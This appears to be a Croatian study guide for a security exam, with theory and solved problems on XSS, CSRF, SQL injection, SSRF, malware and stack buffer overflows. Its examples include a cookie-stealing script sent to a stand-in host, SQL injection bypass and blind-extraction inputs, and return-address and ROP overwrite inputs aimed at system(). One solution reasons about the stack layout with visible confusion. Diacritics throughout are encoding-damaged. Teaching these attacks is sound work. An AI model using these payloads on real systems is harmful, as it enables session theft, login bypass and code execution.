SOP je sigurnosni mehanizam u preglednicima koji sprjeÄava da skripta s jednog web sjediÅ¡ta pristupi podacima drugog sjediÅ¡ta.

**"IzvoriÅ¡te" (origin)** je definirano s TRI stvari:
1. **Protokol** (http ili https)
2. **Domena** (npr. fer.hr)
3. **Port** (npr. :443)

Primjer: `https://fer.hr:443` i `https://fer.hr:8080` su RAZLIÄŒITA izvoriÅ¡ta (razliÄiti portovi)!

### XSS (Cross-Site Scripting)

XSS = napadaÄ umetne zloÄ‡udnu JavaScript skriptu u web stranicu koju drugi korisnici posjeÄ‡uju.

**Dvije vrste XSS-a:**

1. **Pohranjeni (Stored) XSS** â€” skripta je POHRANJENA na posluÅ¾itelju (npr. u bazi podataka, forumu). Svaki korisnik koji posjeti stranicu automatski pokreÄ‡e skriptu. NE zahtijeva da korisnik klikne na link!

2. **Reflektirani (Reflected) XSS** â€” skripta je dio URL-a ili zahtjeva. Korisnik MORA kliknuti na malicioznu poveznicu. Skripta se "odbija" od servera natrag korisniku.

**Primjer XSS napada:**
```html
<script>document.location.href='https://evil.hr/steal?cookie='+document.cookie</script>
```
Ova skripta preusmjerava korisnika na evil.hr i Å¡alje mu kolaÄiÄ‡e sa TRENUTNOG sjediÅ¡ta (ne s evil.hr!).

**VaÅ¾no za ispit:**
- XSS skripta moÅ¾e pristupiti kolaÄiÄ‡ima **samo trenutnog sjediÅ¡ta** (SOP!)
- Ako je na testni-forum.hr postavljen XSS koji Å¡alje kolaÄiÄ‡e na fer.hr, kolaÄiÄ‡ koji se Å¡alje je kolaÄiÄ‡ s **testni-forum.hr** (ne s fer.hr)!
- **HTTPOnly** zastavica na kolaÄiÄ‡u sprjeÄava JavaScript pristup â†’ XSS ne moÅ¾e ukrasti kolaÄiÄ‡

### CSRF (Cross-Site Request Forgery)

CSRF = napadaÄ prevari korisnikov preglednik da izvrÅ¡i akciju na drugom sjediÅ¡tu u ime korisnika.

Primjer: Korisnik je prijavljen na banku. Otvori stranicu napadaÄa koja sadrÅ¾i:
```html
<img src="https://banka.hr/transfer?to=napadac&amount=1000">
```
Preglednik automatski poÅ¡alje zahtjev banci s korisnikovim kolaÄiÄ‡ima!

**Obrana:** CSRF tokeni â€” tajna vrijednost u formi koju napadaÄ ne moÅ¾e predvidjeti.

### SQL Injection

SQL injection = napadaÄ umetne SQL kod kroz korisniÄke unose koji se direktno kopiraju u SQL upit.

**Primjer ranjivog koda:**
```sql
SELECT username FROM users WHERE username = '$u' AND code = '$c';
```
Ako napadaÄ postavi `$u = zeljko' --`, upit postaje:
```sql
SELECT username FROM users WHERE username = 'zeljko' --' AND code = 'bla';
```
`--` je komentar â†’ sve iza se ignorira â†’ provjera koda je zaobiÄ‘ena!

**Tehnike SQL injection-a:**

1. **Komentiranje ostatka upita:** `' --`
2. **OR uvjet:** `' OR '1'='1` â†’ uvijek istinito
3. **UNION napad:** za dohvaÄ‡anje podataka iz drugih tablica
4. **Blind SQL injection:** saznavanje podataka znak-po-znak koristeÄ‡i LIKE operator

**Obrane od SQL injection-a:**
- **Pripremljene izjave (Prepared Statements)** â† NAJBOLJA OBRANA
- **Sanitizacija (escaping) posebnih znakova** (navodnici, itd.)
- **OgraniÄavanje ovlasti DB korisnika**
- Sanitizacija `<script>` oznaka NE pomaÅ¾e jer to je obrana od XSS-a, ne SQL injection-a!

### SSRF (Server-Side Request Forgery)

SSRF = napadaÄ prevari POSLUÅ½ITELJ da izvrÅ¡i HTTP zahtjev na adresu po napadaÄevom izboru.

Primjer: Web aplikacija koja preuzima metapodatke s prijavljenih sjediÅ¡ta. NapadaÄ umjesto legitimnog URL-a moÅ¾e prijaviti:
- `http://localhost:8080/admin` â†’ pristup internim servisima
- `http://169.254.169.254/metadata` â†’ pristup cloud metapodacima (AWS, GCP)
- `http://192.168.1.1` â†’ pristup internoj mreÅ¾i

**ZaÅ¡to je opasno?** Jer posluÅ¾itelj ima pristup INTERNOJ MREÅ½I koji vanjski korisnik nema!

### Web sigurnost â€” kratka pitanja

| Tvrdnja | Odgovor |
|---------|---------|
| Imena domena mogu sadrÅ¾avati hrvatske dijakritiÄke znakove | **DA** (IDN/Punycode) |
| HTTP nema moguÄ‡nost autentifikacije | **NE** (ima Basic Auth, itd.) |
| U SOP-u, izvoriÅ¡te = domena + port | **NE** (treba i protokol!) |
| HTTPOnly zastavica znaÄi da se kolaÄiÄ‡i Å¡alju samo preko HTTPS-a | **NE** (to je Secure flag; HTTPOnly sprjeÄava JS pristup) |
| CSRF tokeni oteÅ¾avaju CSRF napad | **DA** |
| .htaccess moÅ¾e zabraniti izlistavanje direktorija | **DA** |
| Pohranjeni XSS zahtijeva klik na link | **NE** (to je reflektirani XSS) |
| Lokot potvrÄ‘uje autentifikaciju posluÅ¾itelja | **DA** |

## 10.2 RijeÅ¡eni zadaci

### Zadatak 1 (Ispit 2025 â€” XSS napad)
**Na testni-forum.hr postavljen XSS:**
```html
<script>document.location.href='https://fer.hr/cookie=?'+document.cookie</script>
```
**Å to se dogodi?**
- a) admin testni-forum.hr vidi kolaÄiÄ‡ s fer.hr â†’ **NE** (SOP â€” skripta na testni-forum.hr nema pristup kolaÄiÄ‡ima fer.hr)
- b) admin fer.hr vidi kolaÄiÄ‡ s testni-forum.hr â†’ **DA** âœ“ (skripta Äita document.cookie s testni-forum.hr i Å¡alje ga na fer.hr u URL parametru)
- c) kolaÄiÄ‡ nije vidljiv jer HTTPS Å¡ifrira â†’ **NE** (Å¡ifriranje Å¡titi od prisluÅ¡kivanja na mreÅ¾i, ne od XSS-a)

### Zadatak 2 (Ispit 2025 â€” SQL Injection, brava)
**Sustav:**
```sql
SELECT username FROM users WHERE username = '$u' AND code = '$c';
```
Brava se otkljuÄa ako upit vrati redak sa sadrÅ¾ajem $u.

**a) Otvoriti bravu za korisnika 'zeljko' bez znanja koda:**
```
username = zeljko
code = ' OR '1'='1' --
```
Upit postaje:
```sql
SELECT username FROM users WHERE username = 'zeljko' AND code = '' OR '1'='1' --';
```
BuduÄ‡i da AND ima veÄ‡i prioritet od OR:
- `username='zeljko' AND code=''` â†’ false
- `'1'='1'` â†’ true
- false OR true â†’ true â†’ vraÄ‡a SVE retke

ALI problem: upit mora vratiti redak Äiji je sadrÅ¾aj 'zeljko'. Bolje rjeÅ¡enje:
```
username = zeljko' --
code = bilo_sto
```
Upit:
```sql
SELECT username FROM users WHERE username = 'zeljko' --' AND code = 'bilo_sto';
```
Dio `AND code = ...` je zakomentiran! Upit postaje samo provjera username-a â†’ vraÄ‡a 'zeljko' â†’ brava se otvara!

**b) Saznati 4-znamenkasti kod u manje od 100 zahtjeva:**
Koristiti **blind SQL injection** s LIKE operatorom:

1. Pogodi prvu znamenku: Å¡alji redom `code LIKE '0%'`, `code LIKE '1%'`, ... `code LIKE '9%'`
```
username = zeljko' AND code LIKE '0%' --
code = bilo_sto
```
Upit: `SELECT username FROM users WHERE username = 'zeljko' AND code LIKE '0%' --'...`
Ako brava odgovori "Code for 'zeljko' accepted!" â†’ prva znamenka je 0.
InaÄe probaj sljedeÄ‡u. Maksimalno 10 pokuÅ¡aja za prvu znamenku.

2. Ponovi za drugu, treÄ‡u i Äetvrtu znamenku: `LIKE '3__%'`, `LIKE '31_%'`, `LIKE '312_'`

Ukupno: 4 Ã— 10 = **40 zahtjeva** (najgori sluÄaj) << 100 âœ“

### Zadatak 3 (Ispit 2025 â€” SQL injection obrane)
- a) Sanitizacija navodnika â†’ **DA** âœ“
- b) OgraniÄavanje na samo Äitanje â†’ **DA** âœ“ (brava samo Äita iz baze)
- c) Sanitizacija `<script>` â†’ **NE** (to je za XSS, ne za SQL injection)
- d) Pripremljene izjave â†’ **DA** âœ“

### Zadatak 4 (Ispit 2025 â€” SSRF)
**WWW.HR katalog kontaktira prijavljeno sjediÅ¡te da preuzme metapodatke.**
**ZaÅ¡to je ranjiv na SSRF?**

NapadaÄ moÅ¾e prijaviti INTERNU adresu umjesto javnog sjediÅ¡ta, npr:
- `http://localhost/admin` â€” pristup administratorskom suÄelju WWW.HR-a
- `http://192.168.x.x/...` â€” pristup internim servisima u mreÅ¾i WWW.HR-a
- `http://169.254.169.254/...` â€” pristup cloud metapodacima

PosluÅ¾itelj WWW.HR-a Ä‡e izvrÅ¡iti zahtjev s VLASTITE mreÅ¾e, Äime napadaÄ dobiva pristup resursima koji nisu dostupni izvana. SSRF napadaÄ zloupotrebljava posluÅ¾itelj kao proxy za pristup internoj mreÅ¾i.

### Zadatak 5 (Ispit 2025 â€” Web sigurnost kratka pitanja)
- a) Imena domena mogu sadrÅ¾avati dijakritiÄke znakove â†’ **DA**
- b) HTTP nema autentifikaciju â†’ **NE** (ima Basic/Digest auth)
- c) SOP izvoriÅ¡te = domena + port â†’ **NE** (treba i protokol â€” trostruka kombinacija!)
- d) HTTPOnly = kolaÄiÄ‡i samo preko HTTPS â†’ **NE** (HTTPOnly sprjeÄava JS pristup; za HTTPS je Secure flag)
- e) Tokeni oteÅ¾avaju CSRF â†’ **DA**
- f) .htaccess zabranjuje izlistavanje â†’ **DA**
- g) Pohranjeni XSS zahtijeva klik na link â†’ **NE** (to je REFLEKTIRANI XSS)
- h) Lokot potvrÄ‘uje autentifikaciju posluÅ¾itelja â†’ **DA**

---

# POGLAVLJE 11: ZloÄ‡udni kod (Malware) â­

## 11.1 Teorija

### Vrste zloÄ‡udnog koda po naÄinu Å¡irenja

| Vrsta | Kako se Å¡iri | Primjer |
|-------|-------------|---------|
| **Virus** | PrikvaÄi se na legitimni program; Å¡iri se kad korisnik pokrene zaraÅ¾enu datoteku | Macro virusi u Word dokumentima |
| **Crv (Worm)** | Å iri se SAMOSTALNO mreÅ¾om, BEZ interakcije korisnika | WannaCry ransomware |
| **Trojanac (Trojan)** | Maskira se kao koristan/legitiman program; korisnik ga SAM instalira | LaÅ¾ni antivirus |

### KljuÄna razlika: Crv vs. Trojanac vs. Virus

- **Crv**: Å¡iri se SAM, AUTOMATSKI, mreÅ¾om
- **Trojanac**: IZGLEDA kao neÅ¡to korisno, korisnik ga sam pokreÄ‡e
- **Virus**: prikvaÄi se na drugi program, Å¡iri se preko zaraÅ¾enih datoteka

### Vrste zloÄ‡udnog koda po zloÄ‡udnom teretu (payload)

- **Ransomware** â€” Å¡ifrira datoteke i traÅ¾i otkupninu
- **Spyware** â€” Å¡pijunira korisnika (keylogger, snimanje ekrana)
- **RAT (Remote Access Trojan)** â€” daje napadaÄu udaljeni pristup raÄunalu
- **Botnet** â€” zaraÅ¾eno raÄunalo postaje dio mreÅ¾e koju napadaÄ kontrolira

### C&C (Command and Control) posluÅ¾itelj

ZloÄ‡udni kod Äesto komunicira s **C&C posluÅ¾iteljem** â€” to je raÄunalo koje napadaÄ kontrolira i preko kojeg Å¡alje naredbe zaraÅ¾enim raÄunalima.

TipiÄan obrazac:
1. ZloÄ‡udni kod zarazi raÄunalo
2. PeriodiÄki kontaktira C&C posluÅ¾itelj (npr. svakih 10 minuta)
3. Dobije naredbe (npr. PowerShell skriptu) i izvrÅ¡i ih

## 11.2 RijeÅ¡eni zadaci

### Zadatak 1 (Ispit 2023 â€” Guloader i NetWire-RAT)

**Scenarij:** Mirko Å¡alje Word dokument â†’ VB skripta preuzima Guloader.exe â†’ Guloader preuzima NetWire-RAT.exe â†’ RAT kontaktira 185.163.47.168

**a) Je li Guloader.exe crv?**
**NE.** Crv se Å¡iri SAMOSTALNO mreÅ¾om. Guloader se Å¡iri tako da korisnik SAM otvori zaraÅ¾eni Word dokument (phishing). To je Å¡irenje putem SOCIJALNOG INÅ½ENJERINGA, ne automatskog mreÅ¾nog skeniranja. Guloader je bliÅ¾i trojancu ili dropper-u.

**b) Kakvu ulogu ima 185.163.47.168?**
To je **C&C (Command and Control) posluÅ¾itelj**. NetWire-RAT ga kontaktira svakih 10 minuta, dobije PowerShell skriptu i izvrÅ¡i je. NapadaÄ preko njega kontrolira zaraÅ¾ena raÄunala.

**c) Je li NetWire-RAT trojanac?**
**NE u strogom smislu.** Trojanac se MASKIRA kao koristan program â€” korisnik ga sam instalira misleÄ‡i da je neÅ¡to dobro. NetWire-RAT se instalira tajno u pozadini (Guloader ga preuzima bez znanja korisnika). RAT je jednostavno vrsta zloÄ‡udnog tereta, ne trojanac po naÄinu Å¡irenja.

### Zadatak 2 (Ispit 2021/2022 â€” ZloÄ‡udni kod)
**ZloÄ‡udni kod skenira mreÅ¾u, Å¡iri se, Å¡ifrira dokumente, komunicira s adresom:**
- a) Vrsta po Å¡irenju: **crv** (Å¡iri se sam mreÅ¾om, skenira lokalnu mreÅ¾u)
- b) Vrsta po teretu: **ransomware** (Å¡ifrira dokumente)
- c) IP adresa: **C&C (Command & Control) posluÅ¾itelj**
- d) Grupa napadaÄa: **kibernetiÄki kriminalci** (ransomware = financijska motivacija)

---

# POGLAVLJE 12: Preljev spremnika na stogu (Buffer Overflow) â­â­â­

> **NAJTEÅ½I I NAJVIÅ E BODNO VREDNOVAN ZADATAK NA ISPITU!** 6-7 bodova, pojavljuje se na SVAKOM ispitu. UloÅ¾i ekstra vrijeme ovdje!

## 12.1 Teorija

### Kako funkcionira memorija programa

Kada se program izvrÅ¡ava, koristi RAM memoriju organiziranu u segmente:

```
VISOKE ADRESE (npr. 0x7FFFFFFFFFFF)
â”Œâ”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”
â”‚       STOG        â”‚  â† raste PREMA DOLJE (prema niÅ¾im adresama)
â”‚    (Stack)        â”‚
â”‚         â†“         â”‚
â”‚                   â”‚
â”‚         â†‘         â”‚
â”‚    HRPA (Heap)    â”‚  â† raste prema gore
â”œâ”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”¤
â”‚   Globalne var.   â”‚
â”œâ”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”¤
â”‚   Kod programa    â”‚  â† instrukcije
â””â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”˜
NISKE ADRESE (npr. 0x000000400000)
```

### Funkcijski stog (Call Stack)

Svaki put kad se pozove funkcija, na stog se stavljaju:
1. **Argumenti funkcije** (ako ih ima)
2. **Adresa za povratak** (return address) â€” kamo se vratiti kad funkcija zavrÅ¡i
3. **Spremljeni stari RBP** (base pointer) â€” pokazivaÄ na prethodni okvir stoga
4. **Lokalne varijable** â€” prostor za varijable deklarirane u funkciji

**Izgled stoga za jednu funkciju (Linux x86-64):**
```
VIÅ E ADRESE (dno stoga)
â”Œâ”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”
â”‚    argumenti (ako ih ima) â”‚
â”œâ”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”¤
â”‚    adresa za povratak     â”‚  â† OVDJE napadaÄ Å¾eli pisati!
â”œâ”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”¤
â”‚    spremljeni stari RBP   â”‚
â”œâ”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”¤
â”‚    lokalna varijabla 1    â”‚
â”‚    lokalna varijabla 2    â”‚
â”‚    ...                    â”‚
â”‚    lokalna varijabla N    â”‚  â† $RSP (vrh stoga)
â””â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”˜
NIÅ½E ADRESE (vrh stoga)
```

**Stog raste PREMA DOLJE** (prema niÅ¾im adresama), ali pisanje u niz (buffer) ide **PREMA GORE** (prema viÅ¡im adresama). Zato kad prepuniÅ¡ buffer, piÅ¡eÅ¡ PREKO lokanih varijabli, starog RBP-a i ADRESE ZA POVRATAK!

### Little-endian zapis

x86-64 koristi **little-endian**: najniÅ¾i bajt (least significant) je na najniÅ¾oj adresi.

Primjer: Vrijednost `0x0000000040253c` u memoriji:
```
Adresa:  +0   +1   +2   +3   +4   +5   +6   +7
Bajt:    3c   25   40   00   00   00   00   00
```
Najmanji bajt (3c) je na najniÅ¾oj adresi!

### Å to je buffer overflow?

Buffer overflow = napadaÄ upiÅ¡e VIÅ E podataka nego Å¡to buffer (niz) moÅ¾e primiti. ViÅ¡ak podataka "prelije" se preko granica buffera i prepiÅ¡e susjedne memorijske lokacije.

```
NORMALNO:                    PRELJEV:
â”Œâ”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”                 â”Œâ”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”
â”‚  buffer   â”‚ â† ispunjen     â”‚  buffer   â”‚ â† ispunjen
â”œâ”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”¤                 â”œâ”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”¤
â”‚  stari RBPâ”‚ â† netaknut     â”‚ AAAAAAA  â”‚ â† prepisan!
â”œâ”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”¤                 â”œâ”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”¤
â”‚  ret addr â”‚ â† netaknut     â”‚ NAPADAÄŒ  â”‚ â† prepisan adresom napadaÄa!
â””â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”˜                 â””â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”˜
```

### Cilj napadaÄa

Prepisati **adresu za povratak** tako da kad funkcija zavrÅ¡i (ret instrukcija), program skoÄi na adresu po napadaÄevom izboru:
- Adresa funkcije `system("/bin/sh")` â†’ otvori ljusku s admin ovlastima
- Adresa shellcode-a â†’ izvrÅ¡i proizvoljni kod

### ZaÅ¡titni mehanizmi

| ZaÅ¡tita | Å to radi | Kako utjeÄe na napad |
|---------|----------|---------------------|
| **Write-XOR-Execute (W^X)** | Memorija je ili zapisiva ILI izvrÅ¡iva, nikad oboje | Ne moÅ¾eÅ¡ izvrÅ¡iti shellcode koji napiÅ¡eÅ¡ na stog |
| **ASLR** | Randomizira adrese stoga, heap-a, biblioteka pri svakom pokretanju | Ne znaÅ¡ adresu za povratak unaprijed |
| **Kanarinci (Canaries)** | Tajni sluÄajni broj izmeÄ‘u lokalnih varijabli i adrese za povratak | Ako se kanarinac promijeni â†’ program se prekida |

### ROP (Return-Oriented Programming)

Kad je W^X ukljuÄen, ne moÅ¾eÅ¡ staviti shellcode na stog. ALI moÅ¾eÅ¡:
1. NaÄ‡i **gadgete** â€” kratke sekvence instrukcija u kodu programa koje zavrÅ¡avaju s `ret`
2. Staviti adrese gadgeta na stog umjesto adrese za povratak
3. Svaki `ret` skaÄe na sljedeÄ‡i gadget â†’ "lanac" koji radi ono Å¡to Å¾eliÅ¡

### Pop i Ret instrukcije

```asm
pop rdi     ; uzmi 8 bajtova s vrha stoga, stavi u registar rdi, rsp += 8
pop rsi     ; uzmi 8 bajtova s vrha stoga, stavi u registar rsi, rsp += 8
ret         ; uzmi 8 bajtova s vrha stoga, skoÄi na tu adresu
```

### Scanf i Gets â€” zaÅ¡to su opasni

- `gets(buffer)` â€” Äita znakove dok ne naiÄ‘e na `\n`, NEMA provjere veliÄine â†’ klasiÄni buffer overflow
- `scanf("%s", buffer)` â€” Äita do razmaka, NEMA provjere veliÄine â†’ buffer overflow
- `scanf("%d", &n)` â€” Äita broj, ne uzrokuje overflow sam po sebi, ali moÅ¾e dovesti do logiÄkih greÅ¡aka

## 12.2 RijeÅ¡eni zadaci

### Zadatak 1 (Ispit 2023 â€” say_hello, 7 bodova)

**Kod:**
```c
void say_hello() {
    char name[32];
    printf("Enter name: ");
    gets(name);
    printf("Hello %s!\n", name);
}
```

**Stog:**
```
0x00007fffffffdec0  name[0-7]    "mr ander"
0x00007fffffffdec8  name[8-15]   "son\0..."
0x00007fffffffded0  name[16-23]  (ostatak buffera)
0x00007fffffffded8  name[24-31]  (ostatak buffera)
0x00007fffffffdee0  stari RBP    0x00007fffffffdef0
0x00007fffffffdee8  RET adresa   0x0000555555555lca
```

Buffer name ima 32 bajta (adrese dec0 do dedf), zatim 8 bajtova za stari RBP (dee0), pa 8 bajtova za adresu za povratak (dee8).

**Za prepisati RET adresu treba 32 + 8 = 40 bajtova smeÄ‡a, pa onda 8 bajtova nove adrese.**

**a) ZaÅ¡to shellcode ne uspijeva? (W^X je ukljuÄen)**
Write-XOR-Execute zaÅ¡tita znaÄi da je stog ZAPISIV ali NIJE IZVRÅ IV. Shellcode se sprema na stog (jer ga gets() piÅ¡e tamo), ali CPU odbija izvrÅ¡iti kod sa stoga. Dakle, napadaÄ ne moÅ¾e izvrÅ¡iti shellcode na stogu.

**b) Napad sa system() (adresa: 0x00007ffff7c50d60):**

Treba 40 bajtova punjenja + adresa system():
```
Ulaz: AAAA AAAA AAAA AAAA AAAA AAAA AAAA AAAA AAAA AAAA [adresa system]
      |<---------- 40 bajtova punjenja ---------->|  |<-- 8 bajtova -->|
```

U heksadecimalnom: 40 Ã— 0x41 (slovo 'A'), zatim adresa u little-endian:
```
0x00007ffff7c50d60 â†’ bajtovi: 60 0d c5 f7 ff 7f 00 00
```

**PAÅ½NJA:** Ne smijemo koristiti bajtove 0x00 u sredini jer gets() prestaje Äitati na nul-bajtu! Ali 0x00 na kraju je OK jer gets() sam dodaje \0.

Problem: Adresa 0x00007ffff7c50d60 sadrÅ¾i 0x00 bajtove... ali ti bajtovi su na KRAJU (viÅ¡i bajtovi), a little-endian stavlja niÅ¾e bajtove prvi: `60 0d c5 f7 ff 7f 00 00`. Bajtovi 00 su na kraju â€” gets() ih neÄ‡e proÄitati, ali memorija na tom mjestu je ionako bila 0x00, pa neÄ‡e smetati.

Stog nakon napada:
```
0x00007fffffffdec0  0x4141414141414141  AAAAAAAA
0x00007fffffffdec8  0x4141414141414141  AAAAAAAA
0x00007fffffffded0  0x4141414141414141  AAAAAAAA
0x00007fffffffded8  0x4141414141414141  AAAAAAAA
0x00007fffffffdee0  0x4141414141414141  AAAAAAAA (prepisani stari RBP)
0x00007fffffffdee8  0x00007ffff7c50d60  adresa system() (RET)
```

**c) Kanarinci:**
Kanarinac je sluÄajan broj koji se stavlja IZMEÄU lokalnih varijabli i starog RBP/adrese za povratak:
```
0x00007fffffffdec0  name[0-7]
...
0x00007fffffffded8  name[24-31]
0x00007fffffffdee0  KANARINAC (sluÄajna vrijednost)  â† NOVO!
0x00007fffffffdee8  stari RBP
0x00007fffffffdef0  RET adresa
```

Prije povratka iz funkcije, program provjerava kanarinac. Ako je promijenjen â†’ napad detektiran â†’ program se prekida!

**Je li napad iz b) joÅ¡ moguÄ‡ s kanarincima?** NE, osim ako napadaÄ nekako sazna vrijednost kanarinca. Da bi prepisao RET adresu, MORA prepisati i kanarinca. Ali ne zna njegovu vrijednost â†’ detekcija.

**d) Napad s ROP gadgetom (pop rdi; ret na adresi 0x00007ffff7c3adc1):**

Za poziv `system("/bin/sh")` trebamo:
1. Staviti adresu stringa "/bin/sh" u registar rdi
2. Pozvati system()

Gadget na adresi `0x00007ffff7c3adc1`:
```
pop rdi     ; rdi = [vrh stoga], rsp += 8
pop rsi     ; rsi = [vrh stoga], rsp += 8 (ne koristimo, ali moramo popuniti)
pop r14     ; r14 = [vrh stoga], rsp += 8 (ne koristimo)
ret         ; skoÄi na [vrh stoga]
```

Treba: 40 bajtova smeÄ‡a + adresa gadgeta + adresa_stringa_bin_sh + smeÄ‡e za rsi + smeÄ‡e za r14 + adresa system()

ALI â€” trebamo adresu na kojoj se nalazi string "/bin/sh". NapadaÄ mora to pronaÄ‡i u memoriji programa (npr. u libc-u).

Stog:
```
dee8: adresa gadgeta (pop rdi; pop rsi; pop r14; ret)
def0: adresa "/bin/sh"      â† pop rdi uzima ovo
def8: 0x0000000000000000     â† pop rsi uzima ovo (smeÄ‡e)
df00: 0x0000000000000000     â† pop r14 uzima ovo (smeÄ‡e)
df08: adresa system()        â† ret skoÄi ovamo
```

### Zadatak 2 (Ispit 2021/2022 â€” check_admin_password, 6 bodova)

**Kod:**
```c
void check_admin_password() {
    char entered_password[16];
    char admin_password[16];
    printf("Enter password: ");
    scanf("%s", entered_password);
    load_admin_password(admin_password);
    if (!strcmp(admin_password, entered_password))
        login_success();
}
```

**Stog:**
```
0x00007fffffffd900  admin_password[0-7]    "pass\0\0\0\0"
0x00007fffffffd908  admin_password[8-15]   "\0\0\0\0\0\0\0\0"
0x00007fffffffd910  entered_password[0-7]  "mrkva\0\0\0"
0x00007fffffffd918  entered_password[8-15] "\0\0\0\0\0\0\0\0"
0x00007fffffffd920  stari RBP              0x00007fffffffd930
0x00007fffffffd928  RET adresa             0x00000000004012bb
```

Adresa login_success: `0x000000000040253c`

**VAÅ½NO:** entered_password je na NIÅ½IM adresama od admin_password, ali scanf piÅ¡e od entered_password PREMA GORE â†’ prepiÅ¡eÅ¡ i admin_password i stari RBP i RET adresu!

Zapravo, priÄekaj â€” pogledajmo raspored: admin_password je na d900, entered_password na d910. Stog raste prema dolje, pa je entered_password deklariran NAKON admin_password â†’ entered_password je na NIÅ½IM adresama? NE â€” u ovom primjeru admin_password je na d900 (niÅ¾e), entered_password na d910 (viÅ¡e).

Hmm, zapravo je kasnija varijabla na niÅ¾oj adresi: admin_password deklariran prije, entered_password poslije. "Kasnije deklarirane varijable na niÅ¾im adresama" â€” ali u ovom primjeru izgleda da je admin_password na niÅ¾oj adresi. Pogledajmo stog:

entered_password poÄinje na d910, admin_password na d900. entered_password je na VIÅ OJ adresi. Kad scanf piÅ¡e u entered_password, piÅ¡e od d910 prema gore: d910, d911, ... Kad doÄ‘e do d920, prepiÅ¡e stari RBP. Kad doÄ‘e do d928, prepiÅ¡e RET adresu.

**a) Napad â€” poziv login_success:**
Trebamo prepisati od entered_password (d910) do RET adrese (d928):
- 16 bajtova entered_password (d910-d91f)
- 8 bajtova stari RBP (d920-d927)
- 8 bajtova za RET adresu = login_success

Ukupno: 24 bajta smeÄ‡a + 8 bajtova adrese.

PAÅ½NJA: scanf("%s") prestaje Äitati na razmaku i nul-bajtu. Dakle smeÄ‡e ne smije sadrÅ¾avati 0x00 ni razmake!

```
Ulaz: AAAAAAAAAAAAAAAAAAAAAAAA\x3c\x25\x40
      |<--- 24 bajta smeÄ‡a --->||<-adresa->|
```

Little-endian: 0x40253c â†’ bajtovi: 3c 25 40 (ostali bajtovi su 00 â€” scanf ih ne piÅ¡e, ali memorija je veÄ‡ bila 00)

Stog nakon napada:
```
0x00007fffffffd910  0x4141414141414141  AAAAAAAA
0x00007fffffffd918  0x4141414141414141  AAAAAAAA
0x00007fffffffd920  0x4141414141414141  AAAAAAAA (stari RBP prepisan)
0x00007fffffffd928  0x000000000040253c  login_success!
```

**b) Obrana kanarincima:**
Kanarinac bi bio izmeÄ‘u lokalnih varijabli i starog RBP. NapadaÄ mora prepisati kanarinac da bi doÅ¡ao do RET adrese â†’ kanarinac se mijenja â†’ program detektira napad i prekida izvrÅ¡avanje. **Napad iz a) NIJE moguÄ‡ s kanarincima.**

**c) Popravak koda:**
Zamijeniti `scanf("%s", entered_password)` s `scanf("%15s", entered_password)` â€” ograniÄiti unos na 15 znakova (+ nul-terminator = 16 ukupno). Ili koristiti `fgets(entered_password, 16, stdin)`.

### Zadatak 3 (Ispit 2025 â€” read_input, 7 bodova)

**Kod:**
```c
void read_input() {
    int i;
    int index;
    int value;
    int seq[5];
    for (i = 0; i < 2; i++) {
        scanf("%d %x", &index, &value);
        seq[index] = value;
    }
}
```

**Stog (nakon ulaza "0 baba 1 -1"):**
```
0x00007fffffffdb90  seq[0-1]     0xffffffff0000baba  â† $rsp
0x00007fffffffdb98  seq[2-3]     0x0000000000000000
0x00007fffffffdba0  seq[4]/value 0xffffffff00000000
0x00007fffffffdba8  index/i      0x0000000200000001
0x00007fffffffdbb0  stari RBP    0x00007fffffffdbc0  â† $rbp
0x00007fffffffdbb8  RET adresa   0x00006666666661a9
```

Adrese varijabli:
- seq: 0x7fffffffdb90 (20 bajtova = 5 int-ova Ã— 4 bajta)
- value: 0x7fffffffdba4
- index: 0x7fffffffdba8
- i: 0x7fffffffdbac

**KljuÄni uvid:** `seq[index] = value` â€” napadaÄ KONTROLIRA index! Ako stavi index > 4, piÅ¡e IZVAN niza seq! Ovo je **arbitrary write** â€” napadaÄ moÅ¾e pisati na BILO KOJU lokaciju na stogu!

Svaki element seq je int (4 bajta). seq[0] je na adresi db90, seq[1] na db94, seq[2] na db98, itd.
- seq[5] = db90 + 5Ã—4 = db90 + 0x14 = dba4 â†’ to je `value`!
- seq[6] = dba8 â†’ to je `index`!
- seq[7] = dbac â†’ to je `i`!
- seq[8] = dbb0 â†’ stari RBP (donji 4 bajta)
- seq[9] = dbb4 â†’ stari RBP (gornji 4 bajta)
- seq[10] = dbb8 â†’ RET adresa (donji 4 bajta)
- seq[11] = dbbc â†’ RET adresa (gornji 4 bajta)

**a) Napad â€” poziv system() (adresa: 0x7ffff7c58750), s W^X:**

Trebamo prepisati RET adresu (dbb8-dbbf). RET adresa zauzima 8 bajtova = dva int-a.

Donji 4 bajta: seq[10] na adresi dbb8 â†’ index=10, value=0xf7c58750 (donji 4 bajta adrese system)
Gornji 4 bajta: seq[11] na adresi dbbc â†’ index=11, value=0x00007fff (gornji 4 bajta)

ALI â€” petlja ide samo 2 puta! Trebamo oba upisa.

Ulaz: `10 f7c58750 11 7fff`

Stog nakon:
```
0x00007fffffffdbb8  0x00007ffff7c58750  â† RET = adresa system()
```

